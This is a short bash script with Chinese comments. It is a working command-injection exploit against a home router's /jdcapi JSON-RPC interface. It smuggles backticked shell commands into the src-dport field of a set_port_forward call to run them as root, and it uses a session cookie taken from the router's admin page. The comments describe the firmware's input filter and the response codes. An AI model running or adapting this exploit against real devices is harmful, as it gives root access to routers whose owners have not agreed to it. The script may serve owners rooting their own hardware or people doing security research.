#!/usr/bin/env bash
# 02-inject.sh — set_port_forward 命令注入执行器(免拆开telnet的核心)
# 用法: SESSIONID=<后台sessionid> 02-inject.sh "cmd1" ["cmd2" ...]
# 限制: cmd 不能含分号/>>/管道(会被固件前置校验拒掉,返回status:4)
# 原理: /jdcapi JSON-RPC,src-dport 字段 "1234;\`命令\`" 触发root shell执行
set -u
ROUTER_IP=${ROUTER_IP:-192.168.68.1}
S=${SESSIONID:?缺少SESSIONID(登录路由器后台后,F12输入document.cookie获取)}
[ $# -lt 1 ] && { echo "usage: SESSIONID=xxx $0 cmd..."; exit 2; }

for cmd in "$@"; do
  payload=$(printf '%s' "$(printf '{"jsonrpc":"2.0","id":1,"method":"call","params":["%s","jdcapi.static","set_port_forward",{"on-off":1,"name":"t1","proto":"TCP","src-dport":"1234;`%s`","ipaddr":"192.168.1.100","dest-port":"80","edit":1}]}' "$S" "$cmd")")
  resp=$(curl -s -m 10 -X POST "http://$ROUTER_IP/jdcapi" -H 'Content-Type: application/json' --data-binary "$payload")
  case "$resp" in
    *Access*denied*) echo "[$cmd] ❌ 会话无效,重新获取sessionid"; exit 1 ;;
    *status\":1*)    echo "[$cmd] ✅ 已生效: $resp" ;;
    *)               echo "[$cmd] ⚠ 响应: $resp" ;;
  esac
  sleep 0.5
done
